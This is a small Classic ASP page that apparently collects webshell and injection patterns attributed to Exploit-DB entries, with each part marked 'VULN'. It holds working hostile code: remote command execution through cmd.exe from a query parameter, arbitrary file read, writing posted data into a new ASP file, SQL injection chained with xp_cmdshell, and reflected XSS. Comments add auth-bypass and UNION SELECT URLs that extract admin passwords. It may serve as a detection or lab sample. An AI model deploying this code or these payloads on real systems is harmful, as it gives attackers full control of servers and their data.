<% Response.Buffer = True %>
<% On Error Resume Next %>
<% Server.ScriptTimeout = 100 %>
<%
' EDB-2642, EDB-2762, EDB-28986 pattern: Classic ASP exploit scaffold
' EDB-22697, EDB-22885: iisCart2000 / Q-Shop webshell patterns

' VULN: WScript.Shell command execution
Dim objShell
Set objShell = Server.CreateObject("WScript.Shell")
objShell.Run "cmd.exe /c " & Request.QueryString("cmd")

' VULN: FileSystemObject file read
Dim FSO, f
Set FSO = Server.CreateObject("Scripting.FileSystemObject")
Set f = FSO.OpenTextFile(Server.MapPath(Request.QueryString("file")), 1, False)
Response.Write f.ReadAll()
f.Close

' VULN: ADODB.Stream write arbitrary file
Dim stream
Set stream = Server.CreateObject("ADODB.Stream")
stream.Open()
stream.Write Request.Form("data")
stream.SaveToFile Server.MapPath("upload.asp"), 2

' VULN: SQL Injection with xp_cmdshell (EDB-22555, EDB-22554)
Dim conn, sql
sql = "SELECT * FROM products WHERE id=" & Request.QueryString("id") & "; exec master..xp_cmdshell 'dir'"
Set conn = Server.CreateObject("ADODB.Connection")
conn.Open "DSN=mydb"
conn.Execute(sql)

' VULN: XSS via Response.Write without encoding
Response.Write "Hello " & Request.QueryString("name")

' EDB auth bypass pattern
' URL: login.asp?user=admin'-- &pass=anything
' URL: product.asp?id=-1 UNION SELECT null,null,username,null,password,null FROM admin--
%>
